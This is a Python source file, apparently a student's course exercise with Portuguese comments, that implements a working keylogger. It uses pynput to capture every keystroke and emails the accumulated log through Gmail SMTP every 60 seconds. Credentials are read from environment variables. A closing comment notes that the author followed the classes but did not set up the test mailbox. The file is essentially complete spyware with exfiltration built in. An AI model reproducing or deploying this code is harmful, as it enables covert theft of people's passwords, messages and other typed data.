from pynput import keyboard
import smtplib
import os
from threading import Lock, Timer
from email.mime.text import MIMEText

# As credenciais sao lidas do ambiente e nao ficam gravadas no codigo,
# pois assim o arquivo pode ser compartilhado sem expor senhas reais.
EMAIL_ORIGEM = os.getenv("LAB_EMAIL_ORIGEM", "")
EMAIL_DESTINO = os.getenv("LAB_EMAIL_DESTINO", "")
SENHA_EMAIL = os.getenv("LAB_EMAIL_SENHA", "")

# A inicializacao do log evita o erro NameError na primeira execucao da
# funcao enviar_email, antes que alguma tecla tenha sido capturada.
log = ""
log_lock = Lock()

def enviar_email():
    global log

    with log_lock:
        conteudo = log

    if conteudo:
        if not (EMAIL_ORIGEM and EMAIL_DESTINO and SENHA_EMAIL):
            print("Configuracao de e-mail ausente.")
        else:
            msg = MIMEText(conteudo)
            msg["Subject"] = "Dados capturados pelo keylogger"
            msg["From"] = EMAIL_ORIGEM
            msg["To"] = EMAIL_DESTINO

            try:
                with smtplib.SMTP("smtp.gmail.com", 587) as server:
                    server.starttls()
                    server.login(EMAIL_ORIGEM, SENHA_EMAIL)
                    server.send_message(msg)

                with log_lock:
                    log = log[len(conteudo):]
            except Exception as e:
                print("Erro ao enviar:", e)

    # Agendar o envio a cada 60 segundos
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    with log_lock:
        try:
            log += key.char
        except AttributeError:
            if key == keyboard.Key.space:
                log += " "
            elif key == keyboard.Key.enter:
                log += "\n"
            # Compara a tecla especial com o objeto correto, evitando
            # executar o bloco de backspace para todas as teclas especiais.
            elif key == keyboard.Key.backspace:
                log += "[<]"
            else:
                pass

# Inicia o keylogger e o envio automatico

with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()

#eu particularmente não criei o email ficticio para realizr a atividade, 
#mas acompanhei as aulas e entendi como funcionaria.
    